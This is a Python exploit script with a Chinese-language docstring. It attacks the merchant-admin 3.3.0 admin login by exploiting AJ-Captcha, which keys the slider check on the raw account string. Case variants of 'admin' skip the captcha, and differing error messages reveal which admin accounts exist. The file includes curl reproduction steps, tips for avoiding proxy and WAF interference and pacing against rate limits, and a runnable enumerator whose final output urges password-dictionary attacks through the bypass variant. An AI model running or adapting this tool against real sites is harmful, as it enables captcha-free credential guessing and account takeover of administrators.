#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""merchant-admin 3.3.0 后台登录：AJ-Captcha 滑块「按账号原始字符串取键」
-> 大小写变体免滑块 + 管理员账号存在性枚举（无第三方依赖）

================ 适用指纹 ================
- 管理后台登录：POST /sys/login   JSON {"account":"...","password":"..."}
- 滑块预检：    POST /sys/ajstatus JSON {"account":"..."}
                -> {"status":200,"data":{"status":true|false}}
- 验证码服务（AJ-Captcha / anji-plus blockPuzzle）：
    GET  /sys/ajcaptcha  -> {token, secretKey, originalImageBase64, jigsawImageBase64}
    POST /sys/ajcheck    <- {"token","pointJson","captchaType":"blockPuzzle"}
- 失败文案（本实现特有，用于分类）：
    "请滑动滑块验证"             = 该账号需要滑块
    "账号或密码错误"              = 账号存在、口令错（存在型）
    "账号或者密码错误，请检查"    = 账号不存在（不存在型，多一个「者」和「，请检查」）

================ 手工四步（复现实验，全部无 Cookie） ================
  H='www.example.com'; IP='203.0.113.10'
  C="curl -s --resolve $H:443:$IP --noproxy '*' -H 'Content-Type: application/json' https://$H"

  1) 基线：规范账号必须被要求滑块（证明验证码确实开启且服务端校验）
     $C/sys/login -d '{"account":"admin","password":"Probe@2026"}'
     -> {"status":400,"message":"请滑动滑块验证"}

  2) 大小写变体：不再要求滑块，直接进口令校验
     $C/sys/login -d '{"account":"Admin","password":"Probe@2026"}'
     -> {"status":400,"message":"账号或密码错误"}
     同一结果：ADMIN / ADMIn / aDmin / admiN ...

  3) 存在性对照：不存在的账号文案不同（<=16 与 >=17 字符各测一次，排除长度因素）
     $C/sys/login -d '{"account":"q1w2e3r4","password":"Probe@2026"}'
     -> {"status":400,"message":"账号或者密码错误，请检查"}

  4) 交叉验证：预检接口的取键就是原始字符串
     $C/sys/ajstatus -d '{"account":"admin"}'   # -> {"data":{"status":true}}
     $C/sys/ajstatus -d '{"account":"Admin"}'   # -> {"data":{"status":false}}

  补充（证明缺陷只在判定键，不在校验强度）：
     GET /sys/ajcaptcha 取真实 token 后
     POST /sys/ajcheck {"token":"<t>","pointJson":"eyJ4IjoxfQ==","captchaType":"blockPuzzle"}
     -> {"status":400,"message":"请检查密钥是否正确！"}，且该 token 立即失效。

================ 判据（三个事实同时成立） ================
  a. 规范账号 -> 请滑动滑块验证（验证码真开着，不是前端摆设）
  b. 同一口令下某大小写变体 -> 账号或密码错误（无滑块、且账号被解析为已存在）
  c. 随机不存在账号 -> 账号或者密码错误，请检查（文案可区分，排除泛化报错）
  再加 /sys/ajstatus 对 admin=true、对 Admin=false，即证明
  「判定键=原始字符串」而「登录查找=大小写不敏感」。

================ 失败时的常见原因 ================
  - 全部变体仍返回「请滑动滑块验证」：已按 lower()/trim() 规范化取键，或版本不同 -> 本条不适用。
  - 变体直接返回登录成功/302：已拿到会话，不是本条场景。
  - 拿到 WAF/CDN 拦截页或 TLS 重置：本机代理劫持。用 --resolve + --noproxy '*'；
    Python 侧先 unset HTTPS_PROXY/HTTP_PROXY（urllib 会读环境变量）。
  - 文案差异来自账号长度/格式：用 <=16 与 >=17 字符两个随机账号各测一次，一致才归因存在性。
  - 伪造 pointJson 直接过：那是滑块校验没开，属另一类问题；本条的
    「请检查密钥是否正确！」+ token 失效说明校验严格。
  - 频率限制：本缺陷只解决「验证码前置」；独立 IP/账号频控需自行实测，
    先 1 req/s 慢跑二十条观察响应变化，不要假设无限次。

================ 影响面 ================
  - 可对管理员账号做免验证码的口令尝试（每轮换一个未用过的变体）。
  - 可精确枚举管理员账号是否存在（两个文案）。
  - 不直接等于接管：仍需拿到口令。原发现未做口令猜解，未取得管理员 token。

用法:
  python ajcaptcha_case_bypass_enum.py https://HOST [--account admin]
                                        [--password Probe@2026] [--limit 32]
"""

import argparse
import itertools
import json
import ssl
import sys
import urllib.error
import urllib.request

MSG_CAPTCHA = "请滑动滑块验证"
MSG_NO_USER = "账号或者密码错误"   # 不存在型（含「者」）
MSG_BAD_PW = "账号或密码错误"      # 存在型


def _ctx():
    c = ssl.create_default_context()
    c.check_hostname = False
    c.verify_mode = ssl.CERT_NONE
    return c


def post(base, path, payload, timeout=15):
    req = urllib.request.Request(
        base.rstrip("/") + path,
        data=json.dumps(payload).encode(),
        method="POST",
    )
    req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=_ctx()) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def classify(body):
    if MSG_CAPTCHA in body:
        return "captcha"           # 该变体无效，仍要滑块
    if MSG_NO_USER in body:
        return "no_such_account"   # 枚举 oracle 成立
    if MSG_BAD_PW in body:
        return "wrong_password"    # 绕过成功 + 账号存在
    return "unknown"


def variants(acct):
    """生成账号的全部大小写组合（只翻字母），最多 2^n 个。"""
    letters = [(i, ch) for i, ch in enumerate(acct) if ch.isalpha()]
    seen = []
    for bits in itertools.product((0, 1), repeat=len(letters)):
        s = list(acct)
        for (i, ch), up in zip(letters, bits):
            s[i] = ch.upper() if up else ch.lower()
        v = "".join(s)
        if v not in seen:
            seen.append(v)
    return seen


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base", help="https://HOST 或 http://HOST")
    ap.add_argument("--account", default="admin")
    ap.add_argument("--password", default="Probe@2026")
    ap.add_argument("--limit", type=int, default=32)
    a = ap.parse_args()

    # 1) 基线
    _, body = post(a.base, "/sys/login", {"account": a.account, "password": a.password})
    base_cls = classify(body)
    print("[baseline] %-12s -> %-16s %s" % (a.account, base_cls, body[:100]))
    if base_cls != "captcha":
        print("[!] 基线不是“请滑动滑块验证”：验证码未开启/已修复/不是该实现，停止。")
        sys.exit(1)

    # 2) 变体枚举
    hit = None
    for v in variants(a.account)[: a.limit]:
        if v == a.account:
            continue
        _, body = post(a.base, "/sys/login", {"account": v, "password": a.password})
        cls = classify(body)
        print("[login   ] %-12s -> %-16s %s" % (v, cls, body[:100]))
        if cls == "wrong_password" and hit is None:
            hit = v

    # 3) 不存在账号对照（两种长度，排除长度因素）
    for probe in ("q1w2e3r4", "no_such_admin_zz9"):
        _, body = post(a.base, "/sys/login", {"account": probe, "password": a.password})
        print("[control ] %-12s -> %-16s %s" % (probe, classify(body), body[:100]))

    # 4) 预检接口交叉验证
    alt = a.account.capitalize() if a.account.islower() else a.account.swapcase()
    for v in (a.account, alt):
        _, body = post(a.base, "/sys/ajstatus", {"account": v})
        print("[ajstatus] %-12s -> %s" % (v, body[:100]))

    print()
    if hit:
        print("[OK] 绕过成立：账号 %s 需滑块，变体 %s 直接进入口令校验且被判为已存在账号。" % (a.account, hit))
        print("     后续口令字典全部用 %s（或轮换其它变体）提交，无需解滑块。" % hit)
    else:
        print("[NO] 所有变体仍返回滑块/未知文案：目标已修复或取键已规范化。")


if __name__ == "__main__":
    main()
